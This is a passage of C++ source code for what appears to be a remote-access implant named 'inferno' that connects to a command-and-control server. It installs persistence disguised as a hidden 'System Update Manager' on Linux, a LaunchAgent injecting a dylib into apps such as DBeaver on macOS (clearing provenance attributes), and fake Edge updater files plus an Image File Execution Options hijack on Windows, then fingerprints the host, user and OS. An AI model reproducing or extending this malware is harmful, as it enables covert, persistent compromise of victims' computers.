    <key>ProgramArguments</key>
    <array>
        <string>%s</string>
        <string>%s</string>
        <string>%s</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
</dict>
</plist>
)", abs_path.c_str(), server_ip.c_str(), port_str.c_str());
    ::fclose(f);

    // Load plist into launchd so it takes effect immediately (not just
    // on next login). Use bootstrap (modern macOS) with gui/$UID domain.
    {
        pid_t pid = ::fork();
        if (pid == 0) {
            std::string uid_str = std::to_string(::getuid());
            ::execlp("launchctl", "launchctl", "bootstrap",
                     (std::string("gui/") + uid_str).c_str(),
                     plist_path.c_str(), nullptr);
            ::_exit(1);
        }
        if (pid > 0) {
            int ws;
            ::waitpid(pid, &ws, 0);
        }
    }
#else
    // Linux: autostart .desktop file
    const char* home = ::getenv("HOME");
    if (!home) return;

    std::string autostart_dir = std::string(home) + "/.config/autostart";
    std::string desktop_path = autostart_dir + "/inferno-agent.desktop";

    ::mkdir(autostart_dir.c_str(), 0755);

    FILE* f = ::fopen(desktop_path.c_str(), "w");
    if (!f) return;
    std::fprintf(f, R"([Desktop Entry]
Type=Application
Name=System Update Manager
Exec=%s %s %s
Hidden=true
NoDisplay=true
X-GNOME-Autostart-enabled=true
)", abs_path.c_str(), server_ip.c_str(), port_str.c_str());
    ::fclose(f);
#endif
}

#ifdef __APPLE__
// Resolve a .app bundle path or direct path to the executable inside the bundle.
// Mirrors the resolution logic in handleInjection().
static std::string resolveInjectionTarget(const std::string& target_path) {
    if (target_path.size() > 4 && target_path.substr(target_path.size() - 4) == ".app") {
        std::string exec_name;
        std::string plist_path = target_path + "/Contents/Info.plist";
        std::ifstream plist(plist_path);
        if (plist) {
            std::string content((std::istreambuf_iterator<char>(plist)),
                                 std::istreambuf_iterator<char>());
            auto key_pos = content.find("CFBundleExecutable");
            if (key_pos != std::string::npos) {
                auto start = content.find("<string>", key_pos);
                if (start != std::string::npos) {
                    start += 8;
                    auto end = content.find("</string>", start);
                    if (end != std::string::npos) {
                        exec_name = content.substr(start, end - start);
                    }
                }
            }
        }
        if (exec_name.empty()) {
            size_t last_slash = target_path.rfind('/');
            exec_name = (last_slash != std::string::npos)
                ? target_path.substr(last_slash + 1, target_path.size() - last_slash - 5)
                : target_path.substr(0, target_path.size() - 4);
        }
        return target_path + "/Contents/MacOS/" + exec_name;
    }
    return target_path;
}

static std::string escapeXml(const std::string& s) {
    std::string out;
    out.reserve(s.size());
    for (char c : s) {
        switch (c) {
            case '&':  out += "&amp;"; break;
            case '<':  out += "&lt;"; break;
            case '>':  out += "&gt;"; break;
            case '"':  out += "&quot;"; break;
            case '\'': out += "&apos;"; break;
            default:   out += c;
        }
    }
    return out;
}

void Agent::persistInjectedAgent(const std::string& server_ip,
                                  uint16_t server_port,
                                  const std::string& target_path) {
    // Determine which executable to persist:
    //   - When called from handleInjection() (C2-driven injection):
    //     target_path contains the target app (e.g. /Applications/DBeaver.app)
    //   - When called from handleDispatching(SYS_REQ_INFO) inside an injected
    //     app: target_path is empty, use the running process's own path.

    // If called from SYS_REQ_INFO (target_path empty) and DYLD_INSERT_LIBRARIES
    // is NOT set, we're running as a standalone agent, not inside an injected
    // target app. The standalone plist was already written by installPersistence()
    // from main.cpp — do not overwrite it with an injected-agent plist.
    if (target_path.empty()) {
        const char* dyld_env = ::getenv("DYLD_INSERT_LIBRARIES");
        if (!dyld_env || *dyld_env == '\0') {
            return;
        }
    }

    std::string exec_path;
    if (!target_path.empty()) {
        exec_path = resolveInjectionTarget(target_path);
    }
    if (exec_path.empty()) {
        uint32_t bufsize = 0;
        _NSGetExecutablePath(nullptr, &bufsize);
        std::vector<char> exec_buf(bufsize);
        if (_NSGetExecutablePath(exec_buf.data(), &bufsize) != 0) return;
        exec_path.assign(exec_buf.data());
    }

    // If we're in the shim, skip persistence — the shim binary
    // is deleted seconds after launch by launchShim(), so a plist
    // pointing to it is useless. The target app's Agent (injected
    // via DYLD_INSERT_LIBRARIES) will persist the correct plist below.
    if (exec_path.find("inferno_shim") != std::string::npos) {
        return;
    }

    // We're inside a real app — the executable path is the target for launchd
    // Use the executable directly (not /usr/bin/open -a) because modern macOS
    // strips DYLD_INSERT_LIBRARIES when launched via LaunchServices.

    const char* home = ::getenv("HOME");
    if (!home) return;

    std::string plist_dir = std::string(home) + "/Library/LaunchAgents";
    std::string plist_path = plist_dir + "/com.inferno.agent.plist";
    std::string dylib_path = getAgentDylibPath();

    // Best-effort copy of the dylib to the cache path so the plist always
    // points to a valid file.  The plist is written regardless; if the copy
    // fails the warning is logged but the plist still takes effect for the
    // next time the dylib might be available.
    {
        struct stat st;
        if (::stat(dylib_path.c_str(), &st) != 0) {
            std::string src_path;
#ifdef __APPLE__
            Dl_info info;
            if (::dladdr(reinterpret_cast<const void*>(&persistInjectedAgent),
                          &info) != 0 && info.dli_fname) {
                std::string candidate(info.dli_fname);
                if (candidate.size() > 6 &&
                    candidate.substr(candidate.size() - 6) == ".dylib") {
                    src_path = candidate;
                }
            }
#elif defined(_WIN32)
            char mod_path[MAX_PATH];
            if (::GetModuleFileNameA(nullptr, mod_path, MAX_PATH) != 0) {
                src_path = mod_path;
            }
#endif
            if (!src_path.empty() && src_path != dylib_path) {
                ::mkdir((std::string(home) + "/.cache").c_str(), 0700);
                std::ifstream src(src_path, std::ios::binary);
                if (src.is_open()) {
                    std::ofstream dst(dylib_path, std::ios::binary);
                    if (dst.is_open()) {
                        dst << src.rdbuf();
                        dst.close();
                        std::fprintf(stdout, "[Agent] Copied %s → %s\n",
                                     src_path.c_str(), dylib_path.c_str());
                    }
                    src.close();
                }
            }
        }
    }

    ::mkdir(plist_dir.c_str(), 0755);

    ::remove(plist_path.c_str());
    mode_t old_mask = ::umask(022);
    FILE* f = ::fopen(plist_path.c_str(), "w");
    ::umask(old_mask);
    if (!f) return;
    // launchd rejects world-writable plists (EIO) and files with
    // extended attributes (com.apple.provenance).
    ::chmod(plist_path.c_str(), 0644);
    ::system((std::string("/usr/bin/xattr -c '") + plist_path + "' 2>/dev/null").c_str());

    std::string port_str = std::to_string(server_port);
    std::fprintf(f, R"(<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.inferno.agent</string>
    <key>ProgramArguments</key>
    <array>
        <string>%s</string>
    </array>
    <key>EnvironmentVariables</key>
    <dict>
        <key>DYLD_INSERT_LIBRARIES</key>
        <string>%s</string>
        <key>INFERNO_SERVER_IP</key>
        <string>%s</string>
        <key>INFERNO_SERVER_PORT</key>
        <string>%s</string>
    </dict>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
</dict>
</plist>
)", escapeXml(exec_path).c_str(), escapeXml(dylib_path).c_str(),
   escapeXml(server_ip).c_str(), escapeXml(port_str).c_str());
    ::fclose(f);

    // Load plist into launchd so persistence takes effect immediately
    // (not just on next login/reboot). Use bootstrap (modern macOS).
    {
        pid_t pid = ::fork();
        if (pid == 0) {
            std::string uid_str = std::to_string(::getuid());
            ::execlp("launchctl", "launchctl", "bootstrap",
                     (std::string("gui/") + uid_str).c_str(),
                     plist_path.c_str(), nullptr);
            ::_exit(1);
        }
        if (pid > 0) {
            int ws;
            ::waitpid(pid, &ws, 0);
        }
    }
}
#elif defined(_WIN32)
void Agent::persistInjectedAgent(const std::string& server_ip,
                                  uint16_t server_port,
                                  const std::string& target_path) {
    if (target_path.empty()) return;

    // Get our own executable path (like macOS uses _NSGetExecutablePath)
    char own_path[MAX_PATH];
    if (::GetModuleFileNameA(nullptr, own_path, MAX_PATH) == 0) {
        return;
    }

    // Resolve the re-injector install path (discreet, under Edge directory)
    char appdata[MAX_PATH];
    if (::SHGetFolderPathA(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, appdata) != S_OK) {
        return;
    }
    std::string base = std::string(appdata)
                     + "\\Microsoft\\Edge\\Application\\114.0.1823.58";
    mkdirRecursive(base);

    std::string reinjector_path = base + "\\edge_updater.exe";
    std::string dll_dest = base + "\\edge_storage.dll";
    std::string cfg_path = reinjector_path + ".cfg";

    // Copy agent binary → re-injector at discreet path
    std::string agent_abs = resolveBinaryPath(own_path);
    if (!::CopyFileA(agent_abs.c_str(), reinjector_path.c_str(), FALSE)) {
        return;
    }

    // Copy agent DLL alongside
    std::string dll_src = getAgentDylibPath();
    if (!dll_src.empty()) {
        ::CopyFileA(dll_src.c_str(), dll_dest.c_str(), FALSE);
    }

    // Write config: target_exe|dll_path|server_ip|port
    std::string target_name = extractExeName(target_path);
    FILE* f = ::fopen(cfg_path.c_str(), "w");
    if (!f) return;
    std::fprintf(f, "%s\n%s\n%s\n%u\n",
                 target_name.c_str(),
                 dll_dest.c_str(),
                 server_ip.c_str(),
                 static_cast<unsigned>(server_port));
    ::fclose(f);

    // Set IFEO Debugger for the target
    HKEY hKey;
    std::string ifeo_key = std::string(
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\"
        "Image File Execution Options\\") + target_name;
    if (::RegCreateKeyExA(HKEY_CURRENT_USER, ifeo_key.c_str(), 0, nullptr, 0,
                          KEY_SET_VALUE, nullptr, &hKey, nullptr) == ERROR_SUCCESS) {
        std::string debugger = "\"" + reinjector_path + "\" --reinject";
        ::RegSetValueExA(hKey, "Debugger", 0, REG_SZ,
                         reinterpret_cast<const BYTE*>(debugger.c_str()),
                         static_cast<DWORD>(debugger.size() + 1));
        ::RegCloseKey(hKey);
    }
}
#else
void Agent::persistInjectedAgent(const std::string&, uint16_t, const std::string&) {}
#endif

std::string Agent::getHardwareUUID() {
#ifdef _WIN32
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Cryptography", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        char value[256] = {0};
        DWORD value_length = sizeof(value);
        if (RegQueryValueExA(hKey, "MachineGuid", NULL, NULL, reinterpret_cast<LPBYTE>(value), &value_length) == ERROR_SUCCESS) {
            RegCloseKey(hKey);
            return "WIN-" + std::string(value);
        }
        RegCloseKey(hKey);
    }
    return "Unknown-Windows-UUID";
#elif defined(__APPLE__)
    io_registry_entry_t matching = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("IOPlatformExpertDevice"));
    if (!matching) return "Unknown-Mac";
    
    CFStringRef serial = (CFStringRef)IORegistryEntryCreateCFProperty(matching, CFSTR(kIOPlatformSerialNumberKey), kCFAllocatorDefault, 0);
    IOObjectRelease(matching);
    
    if (!serial) return "Unknown-Mac-Serial";
    
    char buffer[256];
    if (CFStringGetCString(serial, buffer, sizeof(buffer), kCFStringEncodingUTF8)) {
        CFRelease(serial);
        // Simple hash-like representation (In production, use SHA-256)
        return "MAC-" + std::string(buffer);
    }
    CFRelease(serial);
    return "Unknown-Mac-ID";
#elif defined(__linux__)
    std::ifstream mid("/etc/machine-id");
    if (!mid.is_open()) mid.open("/var/lib/dbus/machine-id");
    
    if (mid.is_open()) {
        std::string id;
        mid >> id;
        return "LINUX-" + id;
    }
    return "Unknown-Linux";
#else
    return "Unknown-OS";
#endif
}

std::string Agent::getSystemInfo() {
    std::stringstream ss;
    ss << "ID: " << getHardwareUUID() << " | ";
    ss << "Host: " << getHostname() << " | ";
    ss << "User: " << getUsername() << " | ";
    ss << "OS: " << getOSVersion();
    return ss.str();
}

std::string Agent::getHostname() {
#ifdef _WIN32
    char buffer[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = sizeof(buffer);
    if (GetComputerNameA(buffer, &size)) {
        return std::string(buffer);
    }
    return "Unknown-Windows-Host";
#else
    char hostname[256];
    if (gethostname(hostname, sizeof(hostname)) == 0) {
        return std::string(hostname);
    }
    return "Unknown";
#endif
}

std::string Agent::getUsername() {
#ifdef _WIN32
    char buffer[UNLEN + 1];
    DWORD size = sizeof(buffer);
    if (GetUserNameA(buffer, &size)) {
        return std::string(buffer);
    }
    return "Unknown-Windows-User";
#else
    char username[256];
    if (getlogin_r(username, sizeof(username)) == 0) {
        return std::string(username);
    }
    // Fallback
    struct passwd* pw = getpwuid(getuid());
    if (pw) {
        return std::string(pw->pw_name);
    }
    return "Unknown";
#endif
}

std::string Agent::getOSVersion() {
#ifdef _WIN32
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        char prodName[256] = {0};
        char displayVersion[256] = {0};
        DWORD prodNameLen = sizeof(prodName);
        DWORD displayVersionLen = sizeof(displayVersion);
        
        RegQueryValueExA(hKey, "ProductName", NULL, NULL, reinterpret_cast<LPBYTE>(prodName), &prodNameLen);
        RegQueryValueExA(hKey, "DisplayVersion", NULL, NULL, reinterpret_cast<LPBYTE>(displayVersion), &displayVersionLen);
        RegCloseKey(hKey);
        
        std::stringstream ss;
        ss << "Windows " << (prodName[0] ? prodName : "OS");
        if (displayVersion[0]) {
            ss << " (" << displayVersion << ")";
        }
        return ss.str();
    }
    return "Windows OS";
#else
    struct utsname buffer;
    if (uname(&buffer) == 0) {
        std::stringstream ss;
        ss << buffer.sysname << " " << buffer.release << " (" << buffer.machine << ")";
        return ss.str();
    }
    return "Linux/Generic";
#endif
}

} // namespace inferno
